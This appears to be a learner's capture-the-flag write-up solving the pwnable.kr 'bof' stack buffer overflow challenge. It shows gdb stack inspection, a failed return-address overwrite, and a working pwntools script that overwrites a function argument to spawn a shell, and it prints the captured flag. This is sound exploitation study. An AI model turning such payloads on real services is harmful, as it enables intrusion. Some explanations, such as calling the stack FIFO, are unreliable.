# bof

Nana told me that buffer overflow is one of the most common software vulnerability. Is that true?

## Remote

Direct connection: `nc pwnable.kr 10003`

bof binary is running at "nc pwnable.kr 10003" under bof_pwn privilege.
get shell and read flag

## Local run

Run `./run.sh`, then connect with `nc 127.0.0.1 10003`.

For a local shell, run `ssh -p 2222 bof_pwn@127.0.0.1`. Enter the random password printed by `./run.sh`. Each run generates a new password using OpenSSL. Restarting the same container keeps the password.

Both ports bind to localhost. The Docker volume `bof-ssh-host` preserves the SSH host key across rebuilds. Rerunning `./run.sh` replaces the existing container and ends active sessions.

# Buffer overflow

You need to be very careful when reciving inputs from users. Because you don't know what will user write. 

Buffer overflow occurs when you try to write beyond the given memory.

For example, copying string without checking length.

# Let's read the code.

```c
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
void func(int key){
	char overflowme[32];
	printf("overflow me : ");
	gets(overflowme);	// smash me!
	if(key == 0xcafebabe){
		setregid(getegid(), getegid());
		system("/bin/sh");
	}
	else{
		printf("Nah..\n");
	}
}
int main(int argc, char* argv[]){
	func(0xdeadbeef);
	return 0;
}
```

Well, it seems quite simple at first glance.

The program is using gets, which clearly doesn't check string length.

It iterates until it meets '\0'.

We want key to be equal to 0xcafebabe.

Wait. As long as I know, function calls store values in the stack.

Stack stores value FIFO, so, given variable key and overflowme might look like:

0x0000 = &key
0x0004 = overflowme 
0x0008 = overflowme + 1
...
0x0080 = overflowme + 31
0x0084 <--- From this address on, we can manipulate using bof.

So, what am I missing? 

I tried investigation with gdb.

Asm shows that key is at $ebp+8

```
...
0x5f49723c <func+63>    cmpl   $0xcafebabe,0x8(%ebp)
...

(gdb) x/16wx $ebp+8
0xffbad9a0:	0xdeadbeef	0xf5f0466c	0xf5f04b30	0x5f4972b3
```

Yes, there's 0xdeadbeef, which is the value of key.

ebp register stores the stack frame base pointer, so it is likely to store key, the argument of func.

Let's check.

```
(gdb) x/16wx $ebp
0xffbad998:	0xffa59e28	0x5f4972c5	0xdeadbeef	0xf5f0466c
...

0x5f4972c0 <main+35>    call   0x5f4971fd <func>
0x5f4972c5 <main+40>    add    $0x10,%esp
```

Yes, 0x5f4972c5, the return address for func call is stored at $ebp+4

Then what's in $ebp+0? It stores stack frame base address for function callee. Obviously, there's single ebp registers, so we need some place to store current ebp, to resume after returned from called function. So we store current ebp at called function's stack, then update ebp to the new stack address.

Anyway, what we want is bof attack. So let's figure out where the buffer saves input.

overflowme is local variable, so it is likely to be stored near esp, register for stack pointer.

```
(gdb) x/64wx $esp
0xffbad960:	0xed9b6608	0x00000020	0x00000000	0x61616161
0xffbad970:	0x62626261	0x63636262	0x64636363	0x64646464
0xffbad980:	0xed97e100	0x00000000	0xed7544be	0x11378500
0xffbad990:	0xed966000	0xffbada84	0xffbad9b8	0x617902c5
0xffbad9a0:	0xdeadbeef	0xed97466c	0xed974b30	0x617902b3
...
```

I entered `aaaaabbbbbcccccddddd`, so overflowme is at $esp+12.

So, &key - overflowme = 52, so I need 52 characters then 0xcafebebe... Wait, I can't represent 0xcafebebe with ASCII.

That's why I mentioned about what's in ebp. At ebp+4, there's the return address. If we manipulate the return address, we can hijack execution flow.

Fortunatly, address that gets the flag is 0x5f265245, which is ER&_ in ASCII.

```
0x5f265245 <func+72>    call   0x5f265080 <getegid@plt>
```

So, ($ebp+4) - overflowme = 48, so I need 48 characters then ER&_. Let's try.

```bash
$ ./bof
overflow me : aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaER&_
Nah..
*** stack smashing detected ***: terminated
Aborted (core dumped)
```

Well... it failed. I checked with gdb, and found that function address has changed.

```
0x5932c245 <func+72>    call   0x5932c080 <getegid@plt>
// It was 0x5f265245 before.
```

It turns out that ASLR(Address Space Layout Randomization) changes memory addresses like stacks and heaps every execution...

So back to the option 1, overwrite variable key. Is there any other way to input 0xcafebebe?

After asking claude, I found out that I can just pipeline raw bytes through tcp, and there's python library, pwntools, that helps it.

```python
from pwn import *
p = remote('pwnable.kr', 10003)
p.sendline(b'A'*52 + p32(0xcafebabe))
p.sendline(b'cat flag')
p.interactive()
```

```bash
❯ python solve.py
[+] Opening connection to pwnable.kr on port 10003: Done
[*] Switching to interactive mode
overflow me : /bin/sh: 0: can't access tty; job control turned off
$ Daddy_I_just_pwned_a_buff3r!
$ $
```

And it work like a charm.








